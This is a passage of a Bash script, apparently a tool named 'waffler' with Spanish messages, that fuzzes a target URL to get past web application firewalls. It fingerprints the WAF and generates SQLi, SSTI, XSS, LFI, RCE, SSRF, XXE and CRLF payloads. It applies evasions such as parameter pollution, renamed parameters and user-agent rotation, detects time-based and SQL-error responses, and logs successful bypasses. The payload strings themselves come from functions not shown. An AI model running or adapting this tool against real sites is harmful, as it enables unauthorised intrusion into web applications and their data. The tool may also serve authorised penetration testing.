  warn "Baseline parece BLOQUEADO (HTTP ${BASELINE_CODE}, size ${BASELINE_SIZE}B). Esto es bueno: vamos a buscar bypasses."
  # Detect WAF type
  DETECTED_WAF=$(detect_waf "$BODY_FILE" "$BASELINE_CODE")
  [[ -n "$DETECTED_WAF" && "$DETECTED_WAF" != "unknown" ]] && info "WAF detectado: ${BOLD}${DETECTED_WAF}${RESET}"
  # Apply WAF-specific evasions if in auto mode
  if [[ ${AUTO_MODE:-0} -eq 1 && -n "$DETECTED_WAF" && "$DETECTED_WAF" != "unknown" ]]; then
    waf_evasions=$(get_waf_specific_evasions "$DETECTED_WAF")
    if [[ -n "${waf_evasions:-}" ]]; then
      info "Evasiones específicas para $DETECTED_WAF: $waf_evasions"
      EVASION="$waf_evasions"
    fi
  fi
else
  warn "Baseline NO parece bloqueado (HTTP ${BASELINE_CODE}, size ${BASELINE_SIZE}B, ${BASELINE_TIME}s)."
  warn "Igual probaré mutaciones por si hay bypasses más fiables / limpias."
fi

# Benign baseline: replace primary param value with a clean token
BENIGN_CODE=""; BENIGN_SIZE=0; BENIGN_TIME=0
if [[ $NO_BENIGN -eq 0 && ${#TEST_PARAMS[@]} -gt 0 ]]; then
  FIRST_NAME="${TEST_PARAMS[0]%%$'\t'*}"
  BENIGN_URL=$(rebuild_url "$URL" "$FIRST_NAME" "wafflertest123" "raw")
  if [[ -n "$BODY_TEMPLATE" ]]; then
    BENIGN_BODY_DATA=$(build_body "wafflertest123")
    BENIGN_META=$(do_request "$BENIGN_URL" "$TMPDIR/benign.body" "$BENIGN_BODY_DATA")
  else
    BENIGN_META=$(do_request "$BENIGN_URL" "$TMPDIR/benign.body")
  fi
  BENIGN_CODE="${BENIGN_META%%__SIZE__*}"
  rest="${BENIGN_META#*__SIZE__}"
  BENIGN_SIZE="${rest%%__TIME__*}"
  BENIGN_TIME="${rest#*__TIME__}"
  [[ -z "$BENIGN_CODE" ]] && BENIGN_CODE="000"
  [[ -z "$BENIGN_SIZE" ]] && BENIGN_SIZE=0
  [[ -z "$BENIGN_TIME" ]] && BENIGN_TIME=0
  ok "Baseline benigno: HTTP $BENIGN_CODE, ${BENIGN_SIZE}B, ${BENIGN_TIME}s"
fi
echo

# -------------------------
# Shared state across params
# -------------------------
FOUND=0
FOUND_PAYLOAD=""
FOUND_URL=""
FOUND_CODE=""
FOUND_SIZE=""
FOUND_KIND=""
TESTED=0
SQLERR_COUNT=0
BEST_SQLERR_PAYLOAD=""
BEST_SQLERR_URL=""
TIMEHIT_COUNT=0
BEST_TIME_PAYLOAD=""
BEST_TIME_URL=""

save_result() {
  local p="$1" code="$2" size="$3" payload="$4" url="$5" type="$6" kind="$7"
  RESULTS_FILE="/home/mario/Desktop/waffler/bypass_results.txt"
  {
    echo "=== $(date -u '+%Y-%m-%d %H:%M:%S UTC') ==="
    echo "Target: $URL"
    echo "Param: $p"
    echo "Type: $type"
    echo "Kind: $kind"
    echo "Baseline: HTTP $BASELINE_CODE ${BASELINE_SIZE}B"
    echo "Benign: HTTP $BENIGN_CODE ${BENIGN_SIZE}B"
    echo "Bypass: HTTP $code ${size}B"
    echo "Payload: $payload"
    echo "URL: $url"
    echo
  } >> "$RESULTS_FILE"
}

# -------------------------
# Per-parameter worker
# -------------------------
process_param() {
  local PNAME="$1" OVALUE="$2"

  # Use parser-detected types if available, otherwise detect
  local -a PARAM_ATTACK_TYPES=()
  if [[ -n "$P_ATTACK_TYPES" ]]; then
    IFS=',' read -ra PARAM_ATTACK_TYPES <<< "$P_ATTACK_TYPES"
  else
    mapfile -t PARAM_ATTACK_TYPES < <(detect_attack_type "$OVALUE")
  fi

  local PRIMARY_TYPE="${PARAM_ATTACK_TYPES[0]}"

  log "── Parámetro: ${BOLD}${PNAME}${RESET}  (valor: ${YELLOW}${OVALUE:0:80}${RESET})"
  log "   Tipos: ${PRIMARY_TYPE}${DIM}$( [[ ${#PARAM_ATTACK_TYPES[@]} -gt 1 ]] && printf ' +%s' "${PARAM_ATTACK_TYPES[*]:1}" )${RESET}"

  # Generate candidates: mutations of original + seed library per type
  declare -a CANDIDATES=()
  declare -A SEEN_PAYLOADS=()

  add_candidate() {
    local c="$1"
    [[ -z "$c" ]] && return
    [[ -n "${SEEN_PAYLOADS[$c]+x}" ]] && return
    SEEN_PAYLOADS["$c"]=1
    CANDIDATES+=("$c")
  }

  for t in "${PARAM_ATTACK_TYPES[@]}"; do
    while IFS= read -r cand; do add_candidate "$cand"; done < <(generate_mutations "$OVALUE" "$t")
  done

  # Seed payload library per detected type (bounded; smaller when fuzzing all params)
  local seed_limit=80
  [[ $ALL_PARAMS -eq 1 ]] && seed_limit=35
  for t in "${PARAM_ATTACK_TYPES[@]}"; do
    while IFS= read -r cand; do add_candidate "$cand"; done < <(expand_type "$t" "$seed_limit")
    
    # Add DB-specific seeds for SQLi
    if [[ "$t" == "sqli" ]]; then
      for db in mysql postgresql mssql oracle sqlite; do
        while IFS= read -r cand; do add_candidate "$cand"; done < <(seed_$db | head -20)
      done
    fi
    
    # Add template-specific seeds for SSTI
    if [[ "$t" == "ssti" ]]; then
      for tpl in jinja2 twig erb freemarker smarty; do
        while IFS= read -r cand; do add_candidate "$cand"; done < <(seed_$tpl | head -15)
      done
    fi
  done

  # Also seed generic probes for non-detected types (cheap, high value)
  local extra_n=8
  [[ $ALL_PARAMS -eq 1 ]] && extra_n=4
  for t in sqli xss ssti lfi rce nosqli ssrf xxe crlf; do
    local already=0
    for at in "${PARAM_ATTACK_TYPES[@]}"; do [[ "$at" == "$t" ]] && already=1; done
    [[ $already -eq 1 ]] && continue
    while IFS= read -r cand; do add_candidate "$cand"; done < <(seed_payloads "$t" | head -"$extra_n")
  done

  while IFS= read -r cand; do add_candidate "$cand"; done < <(mutate_generic "$OVALUE")

  local TOTAL=${#CANDIDATES[@]}
  [[ "$MAX_PAYLOADS" -gt 0 && "$TOTAL" -gt "$MAX_PAYLOADS" ]] && TOTAL="$MAX_PAYLOADS"

  log "   Payloads: ${BOLD}${TOTAL}${RESET} (de ${#CANDIDATES[@]} generados)"
  echo

  # Param name variants
  declare -a PNAMES=("$PNAME")
  if evasion_enabled "paramname"; then
    PNAMES=()
    while IFS= read -r n; do PNAMES+=("$n"); done < <(param_name_variants "$PNAME" | awk 'NF && !seen[$0]++')
  fi

  local ptested=0
  local payload TEST_URL BODY_DATA META CODE SIZE RTIME rest INSPECT_FILE
  for payload in "${CANDIDATES[@]}"; do
    if [[ "$payload" == "$OVALUE" && "$PNAME" != "__body__" ]]; then continue; fi
    if [[ "$MAX_PAYLOADS" -gt 0 && "$ptested" -ge "$MAX_PAYLOADS" ]]; then break; fi

    # Build body once per payload
    BODY_DATA=""
    if [[ -n "$BODY_TEMPLATE" ]]; then
      BODY_DATA=$(build_body "$payload")
    fi

    for PNAME_VAR in "${PNAMES[@]}"; do
      ((ptested++)) || true
      ((TESTED++)) || true

      # Rotate UA if enabled
      if [[ $UA_ROTATION -eq 1 ]]; then
        rotate_user_agent
      fi

      if [[ "$PNAME" == "__body__" ]]; then
        TEST_URL="$NORMALIZED_URL"
      elif evasion_enabled "hpp"; then
        TEST_URL=$(build_url_hpp "$URL" "$PNAME" "$PNAME_VAR" "$payload")
      else
        TEST_URL=$(rebuild_url "$URL" "$PNAME_VAR" "$payload" "raw" "$PNAME")
      fi

      local BODY_FILE="$TMPDIR/resp_${TESTED}.body"
      if [[ -n "$BODY_DATA" ]]; then
        META=$(do_request "$TEST_URL" "$BODY_FILE" "$BODY_DATA")
      else
        META=$(do_request "$TEST_URL" "$BODY_FILE")
      fi
      CODE="${META%%__SIZE__*}"
      rest="${META#*__SIZE__}"
      SIZE="${rest%%__TIME__*}"
      RTIME="${rest#*__TIME__}"
      [[ -z "$CODE" ]] && CODE="000"
      [[ -z "$SIZE" ]] && SIZE=0
      [[ -z "$RTIME" ]] && RTIME=0

      [[ $DELAY_MS -gt 0 ]] && sleep "$DELAY_SEC"

      if is_blocked "$CODE" "$BODY_FILE" "$BASELINE_SIZE" "$SIZE"; then
        if [[ $VERBOSE -eq 1 ]]; then
          printf "${RED}[BLOCKED]${RESET} [%3d] HTTP %-3s %6sB  %s\n" "$TESTED" "$CODE" "$SIZE" "$(printf '%s' "$payload" | cut -c1-110)"
        else
          printf "${DIM}[x] %d blocked (HTTP %s)%s${RESET}\r" "$TESTED" "$CODE" "          "
        fi
        continue
      fi

      # Redirect follow-up for better classification
      INSPECT_FILE="$BODY_FILE"
      if [[ "$CODE" =~ ^(301|302|303|307|308)$ && $FOLLOW_REDIRECTS -eq 0 ]]; then
        INSPECT_FILE="$TMPDIR/resp_${TESTED}.follow.body"
        COOKIE_JAR="$TMPDIR/cookies_${TESTED}.jar"
        _fcmd=(curl -sS -L -c "$COOKIE_JAR" -b "$COOKIE_JAR" -o "$INSPECT_FILE" -w '%{http_code}' -m "$TIMEOUT" -A "$USER_AGENT" -X "$HTTP_METHOD")
        if [[ $INSECURE -eq 1 ]]; then _fcmd+=(-k); fi
        if [[ -n "$PROXY" ]]; then _fcmd+=(--proxy "$PROXY"); fi
        if [[ -n "$COOKIES" ]]; then _fcmd+=(-H "Cookie: $COOKIES"); fi
        for h in "${CUSTOM_HEADERS[@]}"; do _fcmd+=(-H "$h"); done
        if [[ -n "$BODY_DATA" ]]; then _fcmd+=(--data-raw "$BODY_DATA"); fi
        _fcmd+=("$TEST_URL")
        "${_fcmd[@]}" >/dev/null 2>&1 || true
      fi

      local SQLERR=0
      has_sql_error "$INSPECT_FILE" && SQLERR=1

      looks_like_success "$CODE" "$BODY_FILE" "$BASELINE_CODE" "$BASELINE_SIZE" "$SIZE" "$PRIMARY_TYPE" "$payload"
      local verdict=$?

      local WAF_BYPASSED=0
      if [[ $BASELINE_BLOCKED -eq 1 || $verdict -eq 0 ]]; then
        WAF_BYPASSED=1
      fi

      # Time-based detection: response significantly slower than benign/baseline
      local TIME_HIT=0
      if [[ "$PRIMARY_TYPE" == "sqli" || "$PRIMARY_TYPE" == "nosqli" || "$PRIMARY_TYPE" == "rce" ]]; then
        local ref_time="$BENIGN_TIME"
        awk -v rt="$RTIME" -v bt="$ref_time" 'BEGIN{exit !(rt-bt>=3.0)}' && TIME_HIT=1
        awk -v rt="$RTIME" -v bt="$BASELINE_TIME" 'BEGIN{exit !(rt-bt>=3.0 && bt>0)}' && TIME_HIT=1
      fi

      if [[ $WAF_BYPASSED -eq 1 && $SQLERR -eq 1 ]]; then
        ((SQLERR_COUNT++)) || true
        if [[ -z "$BEST_SQLERR_PAYLOAD" ]]; then
          BEST_SQLERR_PAYLOAD="$payload"; BEST_SQLERR_URL="$TEST_URL"
        fi
        printf "\n"
        warn "WAF BYPASS (pero el payload provocó error SQL en el backend)"
        echo -e "  ${BOLD}HTTP:${RESET}    $CODE"
        echo -e "  ${BOLD}Size:${RESET}    ${SIZE}B (baseline: ${BASELINE_SIZE}B)"
        echo -e "  ${BOLD}Param:${RESET}   ${PNAME_VAR}"
        echo -e "  ${BOLD}Payload:${RESET} ${YELLOW}${payload}${RESET}"
        echo -e "  ${BOLD}URL:${RESET}     ${TEST_URL}"
        echo -e "  ${DIM}Nota: el WAF ya no bloqueó; ajusta el payload para que sea SQL-válido.${RESET}"
        echo
        continue
      fi

      if [[ $TIME_HIT -eq 1 && $CODE =~ ^2 ]]; then
        ((TIMEHIT_COUNT++)) || true
        if [[ -z "$BEST_TIME_PAYLOAD" ]]; then
          BEST_TIME_PAYLOAD="$payload"; BEST_TIME_URL="$TEST_URL"
        fi
        printf "\n"
        ok "POSIBLE BYPASS TIME-BASED (HTTP $CODE, ${RTIME}s vs benigno ${BENIGN_TIME}s)"
        echo -e "  ${BOLD}Param:${RESET}   ${PNAME_VAR}"
        echo -e "  ${BOLD}Payload:${RESET} ${GREEN}${payload}${RESET}"
        echo -e "  ${BOLD}URL:${RESET}     ${TEST_URL}"
        echo
        FOUND=1; FOUND_PAYLOAD="$payload"; FOUND_URL="$TEST_URL"
        FOUND_CODE="$CODE"; FOUND_SIZE="$SIZE"; FOUND_KIND="timebased"
        save_result "$PNAME_VAR" "$CODE" "$SIZE" "$payload" "$TEST_URL" "$PRIMARY_TYPE" "timebased"
        info "Resultado guardado en: /home/mario/Desktop/waffler/bypass_results.txt"
        continue
      fi

      if [[ $verdict -eq 0 || $WAF_BYPASSED -eq 1 ]]; then
        printf "\n"
        ok "POSIBLE BYPASS ENCONTRADO"
        echo -e "  ${BOLD}HTTP:${RESET}    $CODE"
        echo -e "  ${BOLD}Size:${RESET}    ${SIZE}B (baseline: ${BASELINE_SIZE}B)"
        echo -e "  ${BOLD}Time:${RESET}    ${RTIME}s"
        echo -e "  ${BOLD}Param:${RESET}   ${PNAME_VAR}"
        echo -e "  ${BOLD}Payload:${RESET} ${GREEN}${payload}${RESET}"
        echo -e "  ${BOLD}URL:${RESET}     ${TEST_URL}"
        echo
        FOUND=1
        FOUND_PAYLOAD="$payload"
        FOUND_URL="$TEST_URL"
        FOUND_CODE="$CODE"
        FOUND_SIZE="$SIZE"
        FOUND_KIND="bypass"

        save_result "$PNAME_VAR" "$CODE" "$SIZE" "$payload" "$TEST_URL" "$PRIMARY_TYPE" "bypass"
        info "Resultado guardado en: /home/mario/Desktop/waffler/bypass_results.txt"

        if [[ -t 0 && -t 1 ]]; then
          echo
          read -r -p "¿Seguir buscando más bypasses? [s/N]: " ANSWER || ANSWER="n"
          if [[ ! "$ANSWER" =~ ^[sS]$ ]]; then return 0; fi
          echo
        else
          return 0
        fi
      elif [[ $verdict -eq 2 ]]; then
        printf "\n"
        warn "Respuesta 5xx (posible error del backend, revisar manualmente): HTTP $CODE"
        echo -e "  ${BOLD}Payload:${RESET} ${YELLOW}${payload}${RESET}"
        echo -e "  ${BOLD}URL:${RESET}     ${TEST_URL}"
        echo
      else
        if [[ $VERBOSE -eq 1 ]]; then
          printf "${YELLOW}[PASS?]${RESET} [%3d] HTTP %-3s %6sB  %s\n" "$TESTED" "$CODE" "$SIZE" "$(printf '%s' "$payload" | cut -c1-110)"
        else
          printf "${DIM}[.] %d HTTP %s %sB        ${RESET}\r" "$TESTED" "$CODE" "$SIZE"
        fi
      fi
    done
  done
  echo
}

# Run over all target params
for entry in "${TEST_PARAMS[@]}"; do
  PNAME="${entry%%$'\t'*}"
  OVALUE="${entry#*$'\t'}"
  process_param "$PNAME" "$OVALUE"
  if [[ $FOUND -eq 1 && ! -t 0 ]]; then break; fi
done

printf "\n\n"
echo -e "${BOLD}──────── Resumen ────────${RESET}"
echo -e "  Probados:  $TESTED"
echo -e "  Baseline:  HTTP $BASELINE_CODE, ${BASELINE_SIZE}B"
echo -e "  Benigno:   HTTP ${BENIGN_CODE:-?}, ${BENIGN_SIZE}B, ${BENIGN_TIME}s"
if [[ $FOUND -eq 1 ]]; then
  echo -e "  Resultado: ${GREEN}BYPASS ENCONTRADO${RESET} (${FOUND_KIND})"
  echo -e "  Payload:   ${GREEN}${FOUND_PAYLOAD}${RESET}"
  echo -e "  URL:       ${FOUND_URL}"
elif [[ -n "$BEST_SQLERR_PAYLOAD" ]]; then
  echo -e "  Resultado: ${YELLOW}WAF BYPASS PARCIAL (SQL error en backend)${RESET}"
  echo -e "  Payload:   ${YELLOW}${BEST_SQLERR_PAYLOAD}${RESET}"
  echo -e "  URL:       ${BEST_SQLERR_URL}"
  echo -e "  ${DIM}El WAF no bloqueó esta variante, pero la query SQL falló. Ajusta el payload manualmente.${RESET}"
elif [[ $TIMEHIT_COUNT -gt 0 ]]; then
  echo -e "  Resultado: ${YELLOW}DELAY DETECTADO (revisar time-based manualmente)${RESET}"
  echo -e "  Payload:   ${YELLOW}${BEST_TIME_PAYLOAD}${RESET}"
  echo -e "  URL:       ${BEST_TIME_URL}"
else
  echo -e "  Resultado: ${RED}No se encontró un bypass claro${RESET}"
  echo -e "  ${DIM}Sugerencias:${RESET}"
  echo -e "    - Prueba con -v para ver respuestas no bloqueadas"
  echo -e "    - Usa -a para fuzzear todos los parámetros, -p para forzar uno"
  echo -e "    - Añade cookies/headers (-c / -H) si la app requiere sesión"
  echo -e "    - Usa -M POST -d '...{{payload}}...' para APIs JSON"
  echo -e "    - Prueba evasiones: -e hpp,paramname,headers,chunked"
  echo -e "    - Añade -D 500 si el WAF rate-limita, -k si hay problemas TLS"
fi
echo
